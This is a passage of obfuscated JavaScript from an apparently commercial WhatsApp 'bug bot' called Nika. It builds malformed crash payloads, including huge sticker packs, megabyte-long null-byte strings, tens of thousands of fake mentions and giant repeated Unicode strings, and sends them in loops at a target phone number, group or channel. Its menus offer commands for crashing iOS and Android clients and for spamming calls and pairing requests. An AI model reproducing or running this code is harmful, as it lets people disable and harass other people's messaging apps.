      await _0x5e8bb6.relayMessage(_0x90ed14, _0x1964ef.message, {
        'messageId': _0x1964ef.key.id
      });
    }
    async function _0x108458(_0x25562e) {
      let _0x271763 = [];
      for (let _0x56a7c1 = 0x0; _0x56a7c1 < 0x3e8; _0x56a7c1++) {
        _0x271763.push({
          'fileName': "8kblA1s0k900pbLI6X2S6Y7uSr-r751WIUrQOt5-A3k=.webp",
          'isAnimated': true,
          'accessibilityLabel': '',
          'isLottie': false,
          'mimetype': "image/webp"
        });
      }
      const _0x54b70a = {
        'viewOnceMessage': {
          'message': {
            'messageContextInfo': {
              'deviceListMetadata': {},
              'deviceListMetadataVersion': 0x2
            },
            'nativeFlowResponseMessage': {
              'name': "call_permission_request",
              'paramsJson': "\0".repeat(0xf4240),
              'version': 0x3
            },
            'stickerPackMessage': {
              'stickerPackId': '76cd3656-3c76-4109-9b37-62c8a668329f',
              'name': "WOI GRUP KONTOL",
              'publisher': '',
              'stickers': _0x271763,
              'fileLength': "999999999999999",
              'fileSha256': "NURKD/76ZOetxqc+V8dT/zJYRhpHZi9FYgAGNzdQQyM=",
              'fileEncSha256': "/CkFScxebuRGVejPQ8NE0ounWX35rtq+PmkweWejtEs=",
              'mediaKey': "AEkmhMTtPLPha2rHdxtWQtqXBH+g9Jo/+gUw1erHM9s=",
              'directPath': '/v/t62.15575-24/29442218_1217419543131080_7836347641742653699_n.enc?ccb=11-4&oh=01_Q5Aa1QEZWzSJqGIwOUkeDSvpdnDSvVIvGUyVvW_uvgP5uTOePQ&oe=68403E51&_nc_sid=5e03e0',
              'mediaKeyTimestamp': '99999999',
              'trayIconFileName': "e846de1c-ff5f-4768-9ed4-a3ed1c531fe0.png",
              'thumbnailDirectPath': "AjvV1BsQbp1IdsGb4sO/F1O8N6w60Pi2bgimTw/52KU=",
              'thumbnailSha256': "qRcSAXa8fdBBSrYwhAf6Gg7PkjFPbpDqHCo/Keic5O8=",
              'thumbnailEncSha256': 'J7OubZTyLsE/VEQ8fRniRwyjB/fMfWbrCxXG0pGkgZ4=',
              'thumbnailHeight': 0x174876e7ff,
              'thumbnailWidth': 0x2540be3ff,
              'imageDataHash': 'OWY2MjQ0MmMzNGFhZThkOTY5YWM2M2RlMzAyNjg0OGNmZTBkMTMwNTBlYmE0YzAxNzhiMDdkMTBiNzM1NzdlYg==',
              'stickerPackSize': 0x9184e729fff,
              'stickerPackOrigin': 0x9184e729fff,
              'contextInfo': {
                'mentionedJid': Array.from({
                  'length': 0x7530
                }, () => '1' + Math.floor(Math.random() * 0x7a120) + "@s.whatsapp.net"),
                'isSampled': true,
                'participant': _0x25562e,
                'remoteJid': _0x25562e,
                'forwardingScore': 0x260d,
                'isForwarded': true,
                'businessMessageForwardInfo': {
                  'businessOwnerJid': _0x25562e
                },
                'externalAdReply': {
                  'title': "𝐃𝐄𝐏𝐀𝐘 𝐈𝐒 𝐇𝐄𝐑𝐄",
                  'body': "Grup Kontol"
                }
              }
            }
          }
        }
      };
      await _0x5e8bb6.relayMessage(_0x25562e, _0x54b70a, {});
    }
    async function _0x39e6d4(_0x344df3) {
      try {
        const _0x2c5431 = {
          'botInvokeMessage': {
            'message': {
              'newsletterAdminInviteMessage': {
                'newsletterJid': '33333333333333333@newsletter',
                'newsletterName': "𝐍𝐈𝐊𝐀 ☀ 𝐊𝐈𝐋𝐋 𝐆𝐑𝐎𝐔𝐏" + 'ꦾ'.repeat(0x1d4c0),
                'jpegThumbnail': '',
                'caption': 'ꦽ'.repeat(0x1d4c0) + '@0'.repeat(0x1d4c0),
                'inviteExpiration': Date.now() + 0x6c258c00
              }
            }
          },
          'nativeFlowMessage': {
            'messageParamsJson': '',
            'buttons': [{
              'name': "call_permission_request",
              'buttonParamsJson': '{}'
            }, {
              'name': "galaxy_message",
              'paramsJson': {
                'screen_2_OptIn_0': true,
                'screen_2_OptIn_1': true,
                'screen_1_Dropdown_0': "nullOnTop",
                'screen_1_DatePicker_1': "1028995200000",
                'screen_1_TextInput_2': "null@gmail.com",
                'screen_1_TextInput_3': '94643116',
                'screen_0_TextInput_0': "\0".repeat(0x7a120),
                'screen_0_TextInput_1': 'SecretDocu',
                'screen_0_Dropdown_2': '#926-Xnull',
                'screen_0_RadioButtonsGroup_3': '0_true',
                'flow_token': "AQAAAAACS5FpgQ_cAAAAAE0QI3s."
              }
            }]
          },
          'contextInfo': {
            'mentionedJid': Array.from({
              'length': 0x5
            }, () => "0@s.whatsapp.net"),
            'groupMentions': [{
              'groupJid': "0@s.whatsapp.net",
              'groupSubject': "Vampire"
            }]
          }
        };
        await _0x5e8bb6.relayMessage(_0x344df3, _0x2c5431, {
          'userJid': _0x344df3
        });
      } catch (_0x21b9a5) {
        console.error("Error sending newsletter:", _0x21b9a5);
      }
    }
    async function _0x4d9923(_0x35db34, _0x2d455c = true) {
      try {
        const _0x4b055e = {
          'botInvokeMessage': {
            'message': {
              'newsletterAdminInviteMessage': {
                'newsletterJid': "33333333333333333@newsletter",
                'newsletterName': "𝐍𝐈𝐊𝐀 ☀" + 'ꦾ'.repeat(0x1d4c0),
                'jpegThumbnail': '',
                'caption': 'ꦽ'.repeat(0x1d4c0) + '@9'.repeat(0x1d4c0),
                'inviteExpiration': Date.now() + 0x6c258c00
              }
            }
          },
          'nativeFlowMessage': {
            'messageParamsJson': '',
            'buttons': [{
              'name': "call_permission_request",
              'buttonParamsJson': '{}'
            }, {
              'name': 'galaxy_message',
              'paramsJson': {
                'screen_2_OptIn_0': true,
                'screen_2_OptIn_1': true,
                'screen_1_Dropdown_0': "nullOnTop",
                'screen_1_DatePicker_1': '1028995200000',
                'screen_1_TextInput_2': "null@gmail.com",
                'screen_1_TextInput_3': '94643116',
                'screen_0_TextInput_0': "".repeat(0xc350),
                'screen_0_TextInput_1': "SecretDocu",
                'screen_0_Dropdown_2': "#926-Xnull",
                'screen_0_RadioButtonsGroup_3': "0_true",
                'flow_token': 'AQAAAAACS5FpgQ_cAAAAAE0QI3s.'
              }
            }]
          },
          'contextInfo': {
            'mentionedJid': Array.from({
              'length': 0x5
            }, () => '0@s.whatsapp.net'),
            'groupMentions': [{
              'groupJid': "0@s.whatsapp.net",
              'groupSubject': "Vampire Official"
            }]
          }
        };
        await _0x5e8bb6.relayMessage(_0x35db34, _0x4b055e, {
          'userJid': _0x35db34
        });
      } catch (_0x3ab7d2) {
        console.error("Error sending newsletter:", _0x3ab7d2);
      }
    }
    async function _0x3bc6d1(_0x163cf8) {
      for (let _0x4bc0c1 = 0x0; _0x4bc0c1 < 0x3c; _0x4bc0c1++) {
        await _0x30a6fd(_0x163cf8);
        await _0x7d0f12(_0x163cf8);
        await _0x30a6fd(_0x163cf8);
        await VampDelayMess(_0x163cf8);
        await VampCrash(_0x163cf8);
        await VampDelayMess(_0x163cf8);
      }
      console.log(chalk.blue("Sending Crash Hard to " + _0x163cf8 + '☠️'));
    }
    async function _0x1be872(_0x2d1698) {
      for (let _0x56c9bf = 0x0; _0x56c9bf <= 0x64; _0x56c9bf++) {
        await _0x289f7a(_0x2d1698);
        await _0xcfa121(_0x2d1698);
        await _0x149f89(_0x2d1698);
        await _0x237447(_0x2d1698);
        await _0xe55460(_0x2d1698);
        await _0x430acb(_0x2d1698);
      }
      console.log(chalk.blue("Sending Crash Hard to " + _0x2d1698 + '☠️'));
    }
    async function _0x514924(_0x314a12) {
      for (let _0x389a1a = 0x0; _0x389a1a <= 0x64; _0x389a1a++) {
        await _0x17d52f(_0x314a12);
        await _0x17d52f(_0x314a12);
        await _0x17d52f(_0x314a12);
        await _0x30a71f(_0x314a12);
        await _0x17d52f(_0x314a12);
        await _0x3fab15(_0x314a12);
        await _0x3fab15(_0x314a12);
        await _0x30a71f(_0x314a12);
        await _0x3fab15(_0x314a12);
        await _0x3fab15(_0x314a12);
        await _0x30a71f(_0x314a12);
        await _0x3fab15(_0x314a12);
        await _0x3fab15(_0x314a12);
        await _0x30a71f(_0x314a12);
        await _0x3fab15(_0x314a12);
        await _0x3fab15(_0x314a12);
      }
      console.log(chalk.blue("Sending Crash Hard to " + _0x314a12 + '☠️'));
    }
    async function _0x488d84(_0x17251b) {
      for (let _0x265733 = 0x0; _0x265733 <= 0x64; _0x265733++) {
        await _0x17d52f(_0x17251b);
        await _0x17d52f(_0x17251b);
        await _0x17d52f(_0x17251b);
        await _0x17d52f(_0x17251b);
        await _0x30a71f(_0x17251b);
        await _0x3fab15(_0x17251b);
        await _0x3fab15(_0x17251b);
        await _0x30a71f(_0x17251b);
      }
      console.log(chalk.blue("Sending Crash Hard to " + _0x17251b + '☠️'));
    }
    async function _0x35532b(_0x33a403) {
      for (let _0x25e519 = 0x0; _0x25e519 <= 0x32; _0x25e519++) {
        await _0x289f7a(_0x33a403);
        await _0x117921(0x1388);
        await _0xcfa121(_0x33a403);
        await _0x117921(0x1388);
        await _0x1ae0f8(_0x33a403);
        await _0x117921(0x1388);
        await _0x237447(_0x33a403);
        await _0x117921(0x1388);
        await _0xcfa121(_0x33a403);
        await _0x117921(0x1388);
        await _0x430acb(_0x33a403);
        await _0x117921(0x1388);
        await _0x289f7a(_0x33a403);
        await _0x117921(0x1388);
        await _0xcfa121(_0x33a403);
        await _0x117921(0x1388);
        await _0x1ae0f8(_0x33a403);
        await _0x117921(0x1388);
        await _0x237447(_0x33a403);
        await _0x117921(0x1388);
        await _0x289f7a(_0x33a403);
        await _0x117921(0x1388);
        await _0x430acb(_0x33a403);
      }
      console.log(chalk.blue("Sending Crash Hard to " + _0x33a403 + '☠️'));
    }
    const _0x310064 = _0x23a780 => {
      const _0x337837 = [{
        'buttonId': ".owner",
        'buttonText': {
          'displayText': "Developer"
        }
      }, {
        'buttonId': '.buysc',
        'buttonText': {
          'displayText': "Buy Script"
        }
      }];
      const _0x146db2 = {
        'image': {
          'url': 'https://files.catbox.moe/ph2y7k.jpg'
        },
        'caption': _0x23a780,
        'footer': "Nika V13 Gen 2",
        'buttons': _0x337837,
        'headerType': 0x6,
        'contextInfo': {
          'forwardingScore': 0x1869f,
          'isForwarded': true,
          'forwardedNewsletterMessageInfo': {
            'newsletterJid': "120363409362506610@newsletter",
            'serverMessageId': null,
            'newsletterName': "𝐍𝐢𝐤𝐚 𝐕𝟏𝟑 𝐆𝐞𝐧 𝟐"
          },
          'mentionedJid': ['13135550002@s.whatsapp.net']
        },
        'viewOnce': true
      };
      return _0x5e8bb6.sendMessage(_0x160d38.chat, _0x146db2, {
        'quoted': _0x1b4be7
      });
    };
    const _0x169aea = _0x53ce2b => {
      const _0x58a878 = [{
        'buttonId': ".owner",
        'buttonText': {
          'displayText': "Developer"
        }
      }];
      const _0x1b3a2a = {
        'image': {
          'url': "https://files.catbox.moe/ph2y7k.jpg"
        },
        'caption': _0x53ce2b,
        'footer': "Nika V13 Gen 2",
        'buttons': _0x58a878,
        'headerType': 0x6,
        'contextInfo': {
          'forwardingScore': 0x1869f,
          'isForwarded': true,
          'forwardedNewsletterMessageInfo': {
            'newsletterJid': "120363409362506610@newsletter",
            'serverMessageId': null,
            'newsletterName': "𝐍𝐈𝐊𝐀 𝐕𝟏𝟒 𝐆𝐄𝐍 𝟏"
          },
          'mentionedJid': ["13135550002@s.whatsapp.net"]
        },
        'viewOnce': true
      };
      return _0x5e8bb6.sendMessage(_0x160d38.chat, _0x1b3a2a, {
        'quoted': _0x1b4be7
      });
    };
    async function _0x4fe1ca(_0x50eb49, _0x5bfed2, _0x15f1e7, _0x37197d) {
      let _0x5f00cc = generateWAMessageFromContent(_0x160d38.chat, {
        'viewOnceMessage': {
          'message': {
            'messageContextInfo': {
              'deviceListMetadata': {},
              'deviceListMetadataVersion': 0x2
            },
            'interactiveMessage': proto.Message.InteractiveMessage.create({
              'contextInfo': {
                'mentionedJid': [_0x160d38.sender],
                'forwardingScore': 0xf423f,
                'isForwarded': true,
                'forwardedNewsletterMessageInfo': {
                  'newsletterJid': "120363369514105242@newsletter",
                  'newsletterName': "NIKA",
                  'serverMessageId': 0x91
                }
              },
              'body': proto.Message.InteractiveMessage.Body.create({
                'text': _0x5bfed2
              }),
              'footer': proto.Message.InteractiveMessage.Footer.create({
                'text': "© DepayyOfficial"
              }),
              'header': proto.Message.InteractiveMessage.Header.create({
                'title': '',
                'thumbnailUrl': '',
                'gifPlayback': true,
                'subtitle': '',
                'hasMediaAttachment': true,
                ...(await prepareWAMessageMedia({
                  'image': {
                    'url': "https://files.catbox.moe/ph2y7k.jpg"
                  }
                }, {
                  'upload': _0x5e8bb6.waUploadToServer
                }))
              }),
              'gifPlayback': true,
              'nativeFlowMessage': proto.Message.InteractiveMessage.NativeFlowMessage.create({
                'buttons': [{
                  'name': "single_select",
                  'buttonParamsJson': JSON.stringify(_0x15f1e7)
                }]
              })
            })
          }
        }
      }, {
        'quoted': _0x37197d
      });
      await _0x5e8bb6.relayMessage(_0x5f00cc.key.remoteJid, _0x5f00cc.message, {
        'messageId': _0x5f00cc.key.id
      });
    }
    switch (_0x585090) {
      case "menu":
        {
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '☀',
              'key': _0x160d38.key
            }
          });
          let _0x29eec2 = "张伟 hi, " + _0x67393 + " " + _0x5996d5() + ", I'm Nika Whatsapp bot designed and designed with JavaScript technology to help you, use me wisely \n\nᖫ *Nika V14 Gen1* ᖭ\n» Developer : DepayOffc\n» Bot Name : Nika\n» Síte : Bít.ly/NikaV14\n» Version : 14 Gen 1\n» Runtime : " + _0x391ecd(process.uptime()) + "\n» Status : Vip buy only!\n\nNika is ready to help you,Click the button and see what I can do \n";
          let _0x5d78a3 = [{
            'buttonId': ".bugmenu",
            'buttonText': {
              'displayText': 'バグメニュー'
            }
          }, {
            'buttonId': ".funmenu",
            'buttonText': {
              'displayText': "楽しいメニュー"
            }
          }];
          let _0x3c3c31 = {
            'image': {
              'url': "https://files.catbox.moe/ogqkoh.jpg"
            },
            'caption': _0x29eec2,
            'contextInfo': {
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "NIKA V14 GEN 1",
                'body': "© Depayy",
                'thumbnailUrl': "https://files.catbox.moe/ogqkoh.jpg",
                'sourceUrl': " ",
                'mediaType': 0x1,
                'renderLargerThumbnail': true
              }
            },
            'footer': "© D-Nika",
            'buttons': _0x5d78a3,
            'viewOnce': true,
            'headerType': 0x6
          };
          const _0x4378b1 = {
            'buttonId': 'action',
            'buttonText': {
              'displayText': "This Button List"
            },
            'type': 0x4,
            'nativeFlowInfo': {
              'name': "single_select",
              'paramsJson': JSON.stringify({
                'title': '张伟',
                'sections': [{
                  'title': "NIKA V14 GEN 1",
                  'highlight_label': " ",
                  'rows': [{
                    'title': "OWNER MENU",
                    'description': '张伟',
                    'id': ".ownermenu"
                  }, {
                    'title': "DEVELOPER",
                    'description': '张伟',
                    'id': ".owner"
                  }, {
                    'title': "THANKS TO",
                    'description': '张伟',
                    'id': '.tqto'
                  }, {
                    'title': '张伟',
                    'description': '♔',
                    'id': '.allmenu'
                  }]
                }]
              })
            },
            'viewOnce': true
          };
          _0x3c3c31.buttons.push(_0x4378b1);
          await _0x5e8bb6.sendMessage(_0x160d38.chat, _0x3c3c31, {
            'quoted': _0x1b4be7
          });
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'audio': fs.readFileSync("./image/musik1.mp3"),
            'mimetype': "audio/mpeg",
            'ptt': true
          }, {
            'quoted': _0x40eb80
          });
        }
        break;
      case "funmenu":
        {
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '☀',
              'key': _0x160d38.key
            }
          });
          let _0x2dbfb6 = "张伟 hi, " + _0x67393 + " " + _0x5996d5() + ", I'm Nika Whatsapp bot designed and designed with JavaScript technology to help you, use me wisely \n\nᖫ *Nika V14 Gen1* ᖭ\n» Developer : DepayOffc\n» Bot Name : Nika\n» Síte : Bít.ly/NikaV14\n» Version : 14 Gen 1\n» Runtime : " + _0x391ecd(process.uptime()) + "\n» Status : Vip buy only!\n\n[ ♢ ] Fun Menu ♔\n◇ .r34\n◇ .hentaineko\n◇ .tourl \n◇ .rvo \n◇ .swm \n◇ .sticker \n◇ .qc \n◇ .brat\n◇ .bratvid\n◇ .pin \n◇ .cekidch \n◇ .cekidgc \n◇ .yts \n◇ .tiktok \n◇ .capcut \n◇ .reactch \n◇ .sertifikattolol\n◇ .cekkhodam \n◇ .cekganteng\n◇ .hd \n";
          let _0x1c49d5 = [{
            'buttonId': ".menu",
            'buttonText': {
              'displayText': '◇'
            }
          }];
          let _0xbfa4ab = {
            'image': {
              'url': 'https://files.catbox.moe/ogqkoh.jpg'
            },
            'caption': _0x2dbfb6,
            'footer': "Nika V14 Gen 1",
            'buttons': _0x1c49d5,
            'headerType': 0x6,
            'contextInfo': {
              'forwardingScore': 0x1869f,
              'isForwarded': true,
              'forwardedNewsletterMessageInfo': {
                'newsletterJid': '120363409362506610@newsletter',
                'serverMessageId': null,
                'newsletterName': "𝐍𝐈𝐊𝐀 𝐕𝟏𝟒 𝐆𝐄𝐍 𝟏"
              },
              'mentionedJid': ['13135550002@s.whatsapp.net']
            },
            'viewOnce': true
          };
          await _0x5e8bb6.sendMessage(_0x160d38.chat, _0xbfa4ab, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "bugmenu":
        {
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '☀',
              'key': _0x160d38.key
            }
          });
          let _0x35520c = "张伟 hi, " + _0x67393 + " " + _0x5996d5() + ", I'm Nika Whatsapp bot designed and designed with JavaScript technology to help you, use me wisely \n\nᖫ *Nika V14 Gen1* ᖭ\n» Developer : DepayOffc\n» Bot Name : Nika\n» Síte : Bít.ly/NikaV14\n» Version : 14 Gen 1\n» Runtime : " + _0x391ecd(process.uptime()) + "\n» Status : Vip buy only!\n\n[ ♢ ] Bug Menu ♔\n◇ .dep 628xxxx [ Button Bug ] \n◇ .invisible 628xxx\n◇ .blanking 628xxx\n◇ .delayhard 628xxx\n◇ .comboblank 628xxx\n◇ .delaycombo 628xxx\n◇ .kill-ios 628xxx\n◇ .crash-ios 628xxx\n\n[ ♢ ] Bug Saluran ♔\n◇ .bugch [ idch ]\n◇ .crash-saluran [ idch ]\n\n[ ♢ ] Bug Group ♔\n◇ .blanking-group [ Link ]\n◇ .delay-group [ Link ]\n◇ .combobug-group [ Link ]\n\n[ ♢ ] Spam Menu ♔\n◇ .spampair 628xxx|50\n◇ .spamcall 628xxxx\n";
          let _0x2c7b6c = [{
            'buttonId': ".menu",
            'buttonText': {
              'displayText': '◇'
            }
          }];
          let _0x52e25c = {
            'image': {
              'url': "https://files.catbox.moe/ph2y7k.jpg"
            },
            'caption': _0x35520c,
            'footer': "Nika V14 Gen 1",
            'buttons': _0x2c7b6c,
            'headerType': 0x6,
            'contextInfo': {
              'forwardingScore': 0x1869f,
              'isForwarded': true,
              'forwardedNewsletterMessageInfo': {
                'newsletterJid': "120363409362506610@newsletter",
                'serverMessageId': null,
                'newsletterName': "𝐍𝐈𝐊𝐀 𝐕𝟏𝟒 𝐆𝐄𝐍 𝟏"
              },
              'mentionedJid': ["13135550002@s.whatsapp.net"]
            },
            'viewOnce': true
          };
          await _0x5e8bb6.sendMessage(_0x160d38.chat, _0x52e25c, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case 'ownermenu':
        {
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '☀',
              'key': _0x160d38.key
            }
          });
          let _0x5f3de1 = "张伟 hi, " + _0x67393 + " " + _0x5996d5() + ", I'm Nika Whatsapp bot designed and designed with JavaScript technology to help you, use me wisely \n\nᖫ *Nika V14 Gen1* ᖭ\n» Developer : DepayOffc\n» Bot Name : Nika\n» Síte : Bít.ly/NikaV14\n» Version : 14 Gen 1\n» Runtime : " + _0x391ecd(process.uptime()) + "\n» Status : Vip buy only!\n\n[ ♢ ] Owner Menu ♔\n◇ .addmurbug\n◇ .delmurbug\n◇ .addowner\n◇ .delowner\n◇ .addmurbuggc\n◇ .delmurbuggc\n◇ .listmurbug\n◇ .self\n◇ .public\n◇ .clearsession\n";
          let _0x17facd = [{
            'buttonId': ".menu",
            'buttonText': {
              'displayText': '◇'
            }
          }];
          let _0x189680 = {
            'image': {
              'url': "https://files.catbox.moe/ph2y7k.jpg"
            },
            'caption': _0x5f3de1,
            'footer': "Nika V14 Gen 1",
            'buttons': _0x17facd,
            'headerType': 0x6,
            'contextInfo': {
              'forwardingScore': 0x1869f,
              'isForwarded': true,
              'forwardedNewsletterMessageInfo': {
                'newsletterJid': "120363409362506610@newsletter",
                'serverMessageId': null,
                'newsletterName': "𝐍𝐈𝐊𝐀 𝐕𝟏𝟒 𝐆𝐄𝐍 𝟒"
              },
              'mentionedJid': ["13135550002@s.whatsapp.net"]
            },
            'viewOnce': true
          };
          await _0x5e8bb6.sendMessage(_0x160d38.chat, _0x189680, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "allmenu":
        {
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '☀',
              'key': _0x160d38.key
            }
          });
          let _0x209534 = "张伟 hi, " + _0x67393 + " " + _0x5996d5() + ", I'm Nika Whatsapp bot designed and designed with JavaScript technology to help you, use me wisely \n\nᖫ *Nika V14 Gen1* ᖭ\n» Developer : DepayOffc\n» Bot Name : Nika\n» Síte : Bít.ly/NikaV14\n» Version : 14 Gen 1\n» Runtime : " + _0x391ecd(process.uptime()) + "\n» Status : Vip buy only!\n\n[ ♢ ] Bug Menu ♔\n◇ .dep 628xxx [ Button Bug ]\n◇ .invisible 628xxx\n◇ .blanking 628xxx\n◇ .delayhard 628xxx\n◇ .comboblank 628xxx\n◇ .delaycombo 628xxx\n◇ .kill-ios 628xxx\n◇ .crash-ios 628xxx\n\n[ ♢ ] Bug Group ♔\n◇ .blanking-group [ Link ]\n◇ .delay-group [ Link ]\n◇ .combobug-group [ Link ]\n\n[ ♢ ] Bug Saluran ♔\n◇ .bugch [ idch ]\n◇ .crash-saluran [ idch ]\n\n[ ♢ ] Spam Menu ♔\n◇ .spampair 628xxx|50\n◇ .spamcall 628xxxx\n\n[ ♢ ] Owner Menu ♔\n◇ .addmurbug\n◇ .delmurbug\n◇ .addowner\n◇ .delowner\n◇ .addmurbuggc\n◇ .delmurbuggc\n◇ .listmurbug\n◇ .self\n◇ .public\n◇ .clearsession\n\n[ ♢ ] Fun Menu ♔\n◇ .r34\n◇ .hentaineko\n◇ .tourl \n◇ .rvo \n◇ .swm \n◇ .sticker \n◇ .qc \n◇ .brat\n◇ .bratvid\n◇ .pin \n◇ .cekidch \n◇ .cekidgc \n◇ .yts \n◇ .tiktok \n◇ .capcut \n◇ .reactch \n◇ .sertifikattolol\n◇ .cekkhodam \n◇ .cekganteng\n";
          let _0x287c87 = [{
            'buttonId': ".menu",
            'buttonText': {
              'displayText': '◇'
            }
          }];
          let _0x127b2a = {
            'image': {
              'url': "https://files.catbox.moe/ogqkoh.jpg"
            },
            'caption': _0x209534,
            'contextInfo': {
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "NIKA V14 GEN 1",
                'body': "© Depayy",
                'thumbnailUrl': 'https://files.catbox.moe/ogqkoh.jpg',
                'sourceUrl': " ",
                'mediaType': 0x1,
                'renderLargerThumbnail': true
              }
            },
            'footer': "© D-Nika",
            'buttons': _0x287c87,
            'viewOnce': true,
            'headerType': 0x6
          };
          const _0x3abfb5 = {
            'buttonId': "action",
            'buttonText': {
              'displayText': "This Button List"
            },
            'type': 0x4,
            'nativeFlowInfo': {
              'name': 'single_select',
              'paramsJson': JSON.stringify({
                'title': '张伟',
                'sections': [{
                  'title': "NIKA V14 GEN 1",
                  'highlight_label': " ",
                  'rows': [{
                    'title': "DEVELOPER",
                    'description': '张伟',
                    'id': ".owner"
                  }, {
                    'title': "THANKS TO",
                    'description': '张伟',
                    'id': ".tqto"
                  }]
                }]
              })
            },
            'viewOnce': true
          };
          _0x127b2a.buttons.push(_0x3abfb5);
          await _0x5e8bb6.sendMessage(_0x160d38.chat, _0x127b2a, {
            'quoted': _0x1b4be7
          });
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'audio': fs.readFileSync("./image/musik1.mp3"),
            'mimetype': "audio/mpeg",
            'ptt': true
          }, {
            'quoted': _0x40eb80
          });
        }
        break;
      case "dep":
        {
          if (!q) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "*wrong input, example dep 628xxxx!!!*",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x528ccf = q.replace(/[^0-9]/g, '');
          if (_0x528ccf.startsWith('0')) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Nomor dimulai dengan angka 0. Gantilah dengan nomor yang berawalan kode negara\n\nExample : " + (_0x22efe9 + _0x585090) + " 628xxx",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          global.jumlah = q.split('|')[0x1];
          const _0x554ac3 = {
            'title': '张伟',
            'sections': [{
              'title': '张伟',
              'highlight_label': "© Depay ☀",
              'rows': [{
                'title': "𝙄𝙉𝙑𝙄𝙎 𝙁𝙊𝙍 𝘼𝙉𝘿𝙍𝙊",
                'description': '张伟',
                'id': ".bugdepay " + _0x528ccf
              }, {
                'title': "𝐇𝐀𝐑𝐃 𝐈𝐍𝐕𝐈𝐒𝐈𝐁𝐋𝐄",
                'description': '张伟',
                'id': ".invis1 " + _0x528ccf
              }, {
                'title': "𝐂𝐑𝐀𝐒𝐇 𝐈𝐍𝐕𝐈𝐒𝐈𝐁𝐋𝐄",
                'description': '张伟',
                'id': ".invis2 " + _0x528ccf
              }, {
                'title': "𝐈𝐍𝐕𝐈𝐒𝐈𝐁𝐋𝐄 𝐔𝐈",
                'description': '张伟',
                'id': ".invis3 " + _0x528ccf
              }, {
                'title': "𝐇𝐀𝐑𝐃 𝐂𝐎𝐌𝐁𝐎 𝐈𝐍𝐕𝐈𝐒",
                'description': '张伟',
                'id': ".invis4 " + _0x528ccf
              }, {
                'title': "𝐃𝐄𝐋𝐀𝐘 𝐇𝐀𝐑𝐃 𝐈𝐍𝐕𝐈𝐒𝐈𝐁𝐋𝐄",
                'description': '张伟',
                'id': ".invis5 " + _0x528ccf
              }, {
                'title': "𝐁𝐎𝐎𝐌 𝐈𝐍𝐕𝐈𝐒",
                'description': '张伟',
                'id': ".invis6 " + _0x528ccf
              }]
            }, {
              'title': "𝘽𝙇𝘼𝙉𝙆 𝙁𝙊𝙍 𝘼𝙉𝘿𝙍𝙊",
              'highlight_label': "© Depay ☀",
              'rows': [{
                'title': "𝐁𝐋𝐀𝐍𝐊𝐈𝐍𝐆",
                'description': '张伟',
                'id': ".blank1 " + _0x528ccf
              }, {
                'title': "𝐇𝐀𝐑𝐃 𝐁𝐋𝐀𝐍𝐊",
                'description': '张伟',
                'id': ".blank2 " + _0x528ccf
              }, {
                'title': "𝐁𝐋𝐀𝐍𝐊-𝐂𝐋𝐈𝐂𝐊",
                'description': '张伟',
                'id': ".blank3 " + _0x528ccf
              }]
            }, {
              'title': "𝘽𝙐𝙂 𝙁𝙊𝙍 𝙄𝙊𝙎",
              'highlight_label': "© Depay ☀",
              'rows': [{
                'title': "𝐂𝐑𝐀𝐒𝐇-𝐈𝐎𝐒",
                'description': '张伟',
                'id': "bugios1 " + _0x528ccf
              }, {
                'title': "𝐈𝐎𝐒-𝐂𝐑𝐀𝐒𝐇𝐂𝐇𝐀𝐓",
                'description': '张伟',
                'id': "bugios2 " + _0x528ccf
              }, {
                'title': "𝐈𝐏-𝐇𝐀𝐑𝐃𝐁𝐔𝐆",
                'description': '张伟',
                'id': "bugios3 " + _0x528ccf
              }]
            }, {
              'title': "𝙎𝙋𝘼𝙈 𝘽𝙐𝙂",
              'highlight_label': '',
              'rows': [{
                'title': "𝐒𝐏𝐀𝐌 𝐂𝐀𝐋𝐋",
                'description': "spam call",
                'id': "spamcall " + _0x528ccf
              }, {
                'title': "𝐒𝐏𝐀𝐌 𝐏𝐀𝐈𝐑",
                'description': "spam pair",
                'id': ".spampair " + _0x528ccf + "|100"
              }]
            }]
          };
          _0x4fe1ca(_0x160d38.chat, "𝐒𝐄𝐋𝐄𝐂𝐓 𝐁𝐔𝐓𝐓𝐎𝐍 𝐁𝐔𝐆", _0x554ac3, _0x160d38);
        }
        break;
      case 'owner':
        {
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '☀',
              'key': _0x160d38.key
            }
          });
          let _0x238bfc = await prepareWAMessageMedia({
            'image': fs.readFileSync('./image/Nika1.jpg')
          }, {
            'upload': _0x5e8bb6.waUploadToServer
          });
          const _0x50bdd7 = await generateWAMessageFromContent(_0x160d38.chat, {
            'ephemeralMessage': {
              'message': {
                'messageContextInfo': {
